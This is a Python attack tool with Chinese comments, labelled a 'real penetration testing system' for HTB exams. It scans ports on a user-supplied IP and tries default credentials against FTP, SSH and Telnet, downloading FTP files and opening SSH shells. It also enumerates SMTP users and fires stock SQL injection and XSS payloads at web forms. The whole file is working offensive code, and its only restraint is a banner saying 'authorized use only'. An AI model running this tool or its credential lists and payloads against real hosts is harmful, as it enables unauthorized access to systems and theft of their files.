#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
真實滲透測試系統 - 用於HTB考試的實際攻擊工具
⚠️  僅供授權滲透測試和學習使用！
"""

import sys
import os
import time
import json
import random
import socket
import requests
import subprocess
import threading
import paramiko
import ftplib
import telnetlib
import smtplib
import urllib3
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

# 禁用SSL警告
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class RealPenetrationSystem:
    def __init__(self):
        self.session_id = f"REAL_PEN_{int(time.time())}_{random.randint(1000, 9999)}"
        self.targets = {
            'ip': None,
            'ports': [],
            'services': {},
            'credentials': [],
            'shells': [],
            'files_downloaded': []
        }
        self.attack_results = []
        
    def display_banner(self):
        """顯示系統橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║         🔥 真實滲透測試系統 v1.0 🔥                          ║
║                                                              ║
║  ██████╗ ███████╗██╗  ██╗███████╗██████╗ ████████╗███████╗ ║
║  ██╔══██╗██╔════╝██║  ██║██╔════╝██╔══██╗╚══██╔══╝██╔════╝ ║
║  ██████╔╝█████╗  ███████║█████╗  ██████╔╝   ██║   █████╗   ║
║  ██╔══██╗██╔══╝  ██╔══██║██╔══╝  ██╔══██╗   ██║   ██╔══╝   ║
║  ██║  ██║███████╗██║  ██║██║     ██║  ██║   ██║   ███████╗ ║
║  ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝  ╚═╝   ╚═╝   ╚══════╝ ║
║                                                              ║
║  🔥 真實攻擊 • 實際滲透 • 資料竊取 • HTB考試工具          ║
║  ⚠️  僅供授權滲透測試和學習使用！                          ║
╚══════════════════════════════════════════════════════════════╝
        """
        print(banner)
        print(f"🔐 會話ID: {self.session_id}")
        print(f"⏰ 啟動時間: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"🎯 目標: HTB考試環境")
        
    def input_target(self):
        """輸入目標資訊"""
        print(f"\n🎯 輸入攻擊目標")
        print("=" * 50)
        
        # 輸入目標IP
        self.targets['ip'] = input("目標IP地址: ").strip()
        if not self.targets['ip']:
            print("❌ 必須輸入目標IP地址！")
            return False
            
        # 輸入端口範圍
        ports_input = input("端口範圍 (如: 1-1000 或 80,443,22,21): ").strip()
        if ports_input:
            self.targets['ports'] = self.parse_ports(ports_input)
        else:
            # 默認常用端口
            self.targets['ports'] = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443]
            
        print(f"✅ 目標: {self.targets['ip']}")
        print(f"✅ 端口: {len(self.targets['ports'])} 個")
        return True
        
    def parse_ports(self, ports_input):
        """解析端口輸入"""
        ports = []
        try:
            if '-' in ports_input:
                start, end = map(int, ports_input.split('-'))
                ports = list(range(start, end + 1))
            else:
                ports = [int(p.strip()) for p in ports_input.split(',') if p.strip()]
        except:
            print("⚠️  端口格式錯誤，使用默認端口")
            ports = [21, 22, 23, 25, 53, 80, 110, 143, 443, 993, 995, 1433, 3306, 3389, 5432, 5900, 6379, 8080, 8443]
        return ports
        
    def port_scan(self):
        """端口掃描"""
        print(f"\n🔍 開始端口掃描...")
        print(f"🎯 目標: {self.targets['ip']}")
        print(f"📊 掃描端口數: {len(self.targets['ports'])}")
        
        open_ports = []
        
        with ThreadPoolExecutor(max_workers=50) as executor:
            port_futures = {executor.submit(self.check_port, port): port for port in self.targets['ports']}
            
            for future in as_completed(port_futures):
                port = port_futures[future]
                try:
                    is_open = future.result()
                    if is_open:
                        open_ports.append(port)
                        service = self.identify_service(port)
                        self.targets['services'][port] = service
                        print(f"✅ 端口 {port} 開放 - {service}")
                except Exception as e:
                    print(f"❌ 端口 {port} 掃描失敗: {e}")
                    
        print(f"\n📊 掃描完成！發現 {len(open_ports)} 個開放端口")
        return open_ports
        
    def check_port(self, port):
        """檢查單個端口"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(1)
            result = sock.connect_ex((self.targets['ip'], port))
            sock.close()
            return result == 0
        except:
            return False
            
    def identify_service(self, port):
        """識別服務"""
        services = {
            21: 'FTP', 22: 'SSH', 23: 'Telnet', 25: 'SMTP', 53: 'DNS',
            80: 'HTTP', 110: 'POP3', 143: 'IMAP', 443: 'HTTPS', 993: 'IMAPS',
            995: 'POP3S', 1433: 'MSSQL', 3306: 'MySQL', 3389: 'RDP',
            5432: 'PostgreSQL', 5900: 'VNC', 6379: 'Redis', 8080: 'HTTP-Proxy', 8443: 'HTTPS-Alt'
        }
        return services.get(port, 'Unknown')
        
    def ftp_attack(self, port):
        """FTP攻擊"""
        print(f"\n🔓 嘗試FTP攻擊...")
        
        # 常見FTP用戶名和密碼
        common_creds = [
            ('admin', 'admin'), ('root', 'root'), ('ftp', 'ftp'),
            ('anonymous', ''), ('guest', 'guest'), ('test', 'test'),
            ('user', 'password'), ('admin', 'password'), ('root', 'password')
        ]
        
        for username, password in common_creds:
            try:
                ftp = ftplib.FTP()
                ftp.connect(self.targets['ip'], port, timeout=5)
                ftp.login(username, password)
                
                print(f"✅ FTP登入成功: {username}:{password}")
                
                # 列出文件
                files = ftp.nlst()
                print(f"📁 可訪問文件: {len(files)} 個")
                
                # 嘗試下載文件
                for file in files[:5]:  # 只下載前5個文件
                    try:
                        with open(f"ftp_{file}", 'wb') as f:
                            ftp.retrbinary(f'RETR {file}', f.write)
                        print(f"💾 下載文件: {file}")
                        self.targets['files_downloaded'].append(f"ftp_{file}")
                    except:
                        pass
                        
                ftp.quit()
                return True
                
            except Exception as e:
                continue
                
        print("❌ FTP攻擊失敗")
        return False
        
    def ssh_attack(self, port):
        """SSH攻擊"""
        print(f"\n🔓 嘗試SSH攻擊...")
        
        # 常見SSH用戶名和密碼
        common_creds = [
            ('root', 'root'), ('admin', 'admin'), ('user', 'password'),
            ('ubuntu', 'ubuntu'), ('debian', 'debian'), ('centos', 'centos'),
            ('test', 'test'), ('guest', 'guest'), ('admin', 'password')
        ]
        
        for username, password in common_creds:
            try:
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(self.targets['ip'], port, username, password, timeout=5)
                
                print(f"✅ SSH登入成功: {username}:{password}")
                
                # 執行命令
                stdin, stdout, stderr = ssh.exec_command('id')
                result = stdout.read().decode().strip()
                print(f"🔍 用戶資訊: {result}")
                
                # 嘗試獲取shell
                shell = ssh.invoke_shell()
                self.targets['shells'].append({
                    'type': 'SSH',
                    'connection': ssh,
                    'shell': shell,
                    'credentials': f"{username}:{password}"
                })
                
                print(f"🐚 SSH Shell 已建立")
                return True
                
            except Exception as e:
                continue
                
        print("❌ SSH攻擊失敗")
        return False
        
    def web_attack(self, port):
        """Web攻擊"""
        print(f"\n🌐 嘗試Web攻擊...")
        
        protocol = 'https' if port == 443 else 'http'
        url = f"{protocol}://{self.targets['ip']}:{port}"
        
        try:
            # 檢查網站
            response = requests.get(url, timeout=5, verify=False)
            print(f"✅ 網站可訪問: {url}")
            print(f"📊 狀態碼: {response.status_code}")
            
            # 目錄遍歷攻擊
            common_dirs = ['admin', 'login', 'wp-admin', 'phpmyadmin', 'config', 'backup', 'test']
            
            for dir_name in common_dirs:
                try:
                    dir_url = f"{url}/{dir_name}"
                    dir_response = requests.get(dir_url, timeout=3, verify=False)
                    if dir_response.status_code == 200:
                        print(f"🔍 發現目錄: {dir_url}")
                except:
                    pass
                    
            # 嘗試SQL注入
            self.sql_injection_attack(url)
            
            # 嘗試XSS
            self.xss_attack(url)
            
        except Exception as e:
            print(f"❌ Web攻擊失敗: {e}")
            
    def sql_injection_attack(self, url):
        """SQL注入攻擊"""
        print(f"💉 嘗試SQL注入...")
        
        # 常見SQL注入payload
        payloads = [
            "' OR '1'='1", "' OR 1=1--", "admin'--", "admin'#",
            "' UNION SELECT 1,2,3--", "' AND 1=1--", "1' OR '1'='1"
        ]
        
        # 檢查是否有登入表單
        try:
            response = requests.get(url, timeout=5, verify=False)
            if 'login' in response.text.lower() or 'username' in response.text.lower():
                print(f"🔍 發現登入表單，嘗試SQL注入...")
                
                for payload in payloads:
                    data = {'username': payload, 'password': 'test'}
                    try:
                        response = requests.post(url, data=data, timeout=5, verify=False)
                        if 'error' in response.text.lower() or 'sql' in response.text.lower():
                            print(f"💉 可能的SQL注入點: {payload}")
                    except:
                        pass
        except:
            pass
            
    def xss_attack(self, url):
        """XSS攻擊"""
        print(f"🎯 嘗試XSS攻擊...")
        
        # 常見XSS payload
        payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            'javascript:alert("XSS")',
            '<svg onload=alert("XSS")>'
        ]
        
        # 檢查是否有搜索框或評論框
        try:
            response = requests.get(url, timeout=5, verify=False)
            if 'search' in response.text.lower() or 'comment' in response.text.lower():
                print(f"🔍 發現可能的輸入點，嘗試XSS...")
                
                for payload in payloads:
                    data = {'search': payload, 'comment': payload}
                    try:
                        response = requests.post(url, data=data, timeout=5, verify=False)
                        if payload in response.text:
                            print(f"🎯 可能的XSS點: {payload}")
                    except:
                        pass
        except:
            pass
            
    def telnet_attack(self, port):
        """Telnet攻擊"""
        print(f"\n🔓 嘗試Telnet攻擊...")
        
        try:
            tn = telnetlib.Telnet(self.targets['ip'], port, timeout=5)
            
            # 嘗試常見用戶名密碼
            common_creds = [
                ('admin', 'admin'), ('root', 'root'), ('user', 'password'),
                ('guest', 'guest'), ('test', 'test')
            ]
            
            for username, password in common_creds:
                try:
                    tn.read_until(b"login: ", timeout=2)
                    tn.write(username.encode('ascii') + b"\n")
                    tn.read_until(b"Password: ", timeout=2)
                    tn.write(password.encode('ascii') + b"\n")
                    
                    response = tn.read_very_eager().decode('ascii')
                    if 'incorrect' not in response.lower() and 'failed' not in response.lower():
                        print(f"✅ Telnet登入成功: {username}:{password}")
                        tn.close()
                        return True
                        
                except:
                    continue
                    
            tn.close()
            print("❌ Telnet攻擊失敗")
            
        except Exception as e:
            print(f"❌ Telnet連接失敗: {e}")
            
        return False
        
    def smtp_attack(self, port):
        """SMTP攻擊"""
        print(f"\n📧 嘗試SMTP攻擊...")
        
        try:
            server = smtplib.SMTP(self.targets['ip'], port, timeout=5)
            server.ehlo()
            
            # 嘗試VRFY命令
            common_users = ['admin', 'root', 'user', 'test', 'guest']
            
            for user in common_users:
                try:
                    code, message = server.verify(user)
                    if code == 250:
                        print(f"✅ 發現用戶: {user}")
                except:
                    pass
                    
            server.quit()
            
        except Exception as e:
            print(f"❌ SMTP攻擊失敗: {e}")
            
    def execute_attack(self):
        """執行攻擊"""
        print(f"\n🚀 開始執行攻擊...")
        print("=" * 50)
        
        # 端口掃描
        open_ports = self.port_scan()
        
        if not open_ports:
            print("❌ 沒有發現開放端口！")
            return
            
        # 根據服務類型執行攻擊
        for port in open_ports:
            service = self.targets['services'].get(port, 'Unknown')
            print(f"\n🎯 攻擊端口 {port} ({service})")
            
            if service == 'FTP':
                self.ftp_attack(port)
            elif service == 'SSH':
                self.ssh_attack(port)
            elif service in ['HTTP', 'HTTPS']:
                self.web_attack(port)
            elif service == 'Telnet':
                self.telnet_attack(port)
            elif service == 'SMTP':
                self.smtp_attack(port)
            else:
                print(f"⚠️  未知服務，跳過攻擊")
                
        print(f"\n✅ 攻擊執行完成！")
        
    def show_results(self):
        """顯示攻擊結果"""
        print(f"\n📊 攻擊結果摘要")
        print("=" * 50)
        
        print(f"🎯 目標IP: {self.targets['ip']}")
        print(f"🔓 開放端口: {len(self.targets['services'])}")
        print(f"📁 下載文件: {len(self.targets['files_downloaded'])}")
        print(f"🐚 獲得Shell: {len(self.targets['shells'])}")
        
        if self.targets['files_downloaded']:
            print(f"\n📁 下載的文件:")
            for file in self.targets['files_downloaded']:
                print(f"  • {file}")
                
        if self.targets['shells']:
            print(f"\n🐚 獲得的Shell:")
            for shell in self.targets['shells']:
                print(f"  • {shell['type']} - {shell['credentials']}")
                
    def save_results(self):
        """保存結果"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        filename = f"penetration_results_{timestamp}.json"
        
        data = {
            'session_id': self.session_id,
            'target_ip': self.targets['ip'],
            'attack_time': datetime.now().isoformat(),
            'open_ports': list(self.targets['services'].keys()),
            'services': self.targets['services'],
            'files_downloaded': self.targets['files_downloaded'],
            'shells_obtained': len(self.targets['shells'])
        }
        
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                json.dump(data, f, ensure_ascii=False, indent=2)
            print(f"\n💾 結果已保存到: {filename}")
        except Exception as e:
            print(f"❌ 保存失敗: {e}")
            
    def main_menu(self):
        """主選單"""
        while True:
            print(f"\n🔥 真實滲透測試系統主選單")
            print("=" * 50)
            print("1. 🎯 輸入攻擊目標")
            print("2. 🔍 端口掃描")
            print("3. 🚀 執行攻擊")
            print("4. 📊 查看結果")
            print("5. 💾 保存結果")
            print("6. ❌ 退出")
            
            choice = input(f"\n請選擇操作 (1-6): ").strip()
            
            if choice == '1':
                self.input_target()
            elif choice == '2':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.port_scan()
            elif choice == '3':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.execute_attack()
            elif choice == '4':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.show_results()
            elif choice == '5':
                if not self.targets['ip']:
                    print("❌ 請先輸入攻擊目標！")
                else:
                    self.save_results()
            elif choice == '6':
                print("👋 感謝使用真實滲透測試系統！")
                break
            else:
                print("❌ 無效選擇，請重新輸入")
                
    def run(self):
        """運行系統"""
        try:
            self.display_banner()
            self.main_menu()
        except KeyboardInterrupt:
            print("\n⏹️  系統已中斷")
        except Exception as e:
            print(f"❌ 系統錯誤: {e}")

def main():
    """主函數"""
    try:
        system = RealPenetrationSystem()
        system.run()
    except KeyboardInterrupt:
        print("\n⏹️  程式已中斷")
    except Exception as e:
        print(f"❌ 程式錯誤: {e}")

if __name__ == "__main__":
    main()
